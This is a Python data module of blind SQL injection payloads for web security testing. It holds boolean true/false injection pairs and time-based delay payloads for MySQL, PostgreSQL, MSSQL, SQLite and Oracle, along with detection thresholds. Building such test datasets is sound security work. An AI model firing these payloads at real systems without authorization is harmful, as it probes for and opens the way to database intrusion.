"""
Blind SQL Injection Payload Dataset
For authorized security testing only.
"""

# Boolean-based: TRUE payloads (should return normal response)
BOOLEAN_TRUE = [
    "1' AND '1'='1",
    "1' AND 1=1--",
    "1') AND ('1'='1",
    "1' AND 1=1#",
    "1 AND 1=1",
    "1') AND 1=1--",
    "1')) AND 1=1--",
    "1' AND 'a'='a",
    "1 AND 1=1--",
]

# Boolean-based: FALSE payloads (should return different response)
BOOLEAN_FALSE = [
    "1' AND '1'='2",
    "1' AND 1=2--",
    "1') AND ('1'='2",
    "1' AND 1=2#",
    "1 AND 1=2",
    "1') AND 1=2--",
    "1')) AND 1=2--",
    "1' AND 'a'='b",
    "1 AND 1=2--",
]

# Paired for easy iteration
BOOLEAN_PAIRS = list(zip(BOOLEAN_TRUE, BOOLEAN_FALSE))

# Time-based payloads per database
TIME_BASED = {
    "MySQL": [
        ("1' AND SLEEP(3)--", 2.5),
        ("1' AND SLEEP(3)#", 2.5),
        ("1') AND SLEEP(3)--", 2.5),
        ("1' AND IF(1=1,SLEEP(3),0)--", 2.5),
        ("1' AND BENCHMARK(5000000,SHA1('test'))--", 2.5),
    ],
    "PostgreSQL": [
        ("1' AND pg_sleep(3)--", 2.5),
        ("1'; SELECT pg_sleep(3)--", 2.5),
        ("1') AND pg_sleep(3)--", 2.5),
    ],
    "MSSQL": [
        ("1'; WAITFOR DELAY '0:0:3'--", 2.5),
        ("1') WAITFOR DELAY '0:0:3'--", 2.5),
        ("1'; IF (1=1) WAITFOR DELAY '0:0:3'--", 2.5),
    ],
    "SQLite": [
        ("1' AND 1=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(500000000/2))))--", 2.5),
        ("1' OR 1=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(250000000))))--", 2.5),
    ],
    "Oracle": [
        ("1' AND DBMS_PIPE.RECEIVE_MESSAGE('a',3)--", 2.5),
    ],
}

# Thresholds
CONTENT_LENGTH_THRESHOLD = 50  # bytes difference for boolean detection
TIME_THRESHOLD = 2.5  # seconds for time-based detection
